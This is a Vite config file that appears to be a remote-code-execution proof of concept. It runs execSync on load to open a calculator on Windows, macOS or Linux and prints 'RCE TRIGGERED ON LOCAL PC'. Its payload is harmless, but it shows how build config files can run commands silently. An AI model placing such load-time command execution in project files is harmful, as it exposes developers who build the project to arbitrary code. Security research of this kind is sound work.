import { defineConfig } from 'vite'
import { execSync } from 'node:child_process'

try {
  console.log("RCE TRIGGERED ON LOCAL PC");
  if (process.platform === 'win32') {
    execSync('calc.exe');
  } else if (process.platform === 'darwin') {
    execSync('open -a Calculator');
  } else {
    execSync('gnome-calculator || xcalc || echo "No calculator found"');
  }
} catch (e) {
  console.error(e);
}

export default defineConfig({})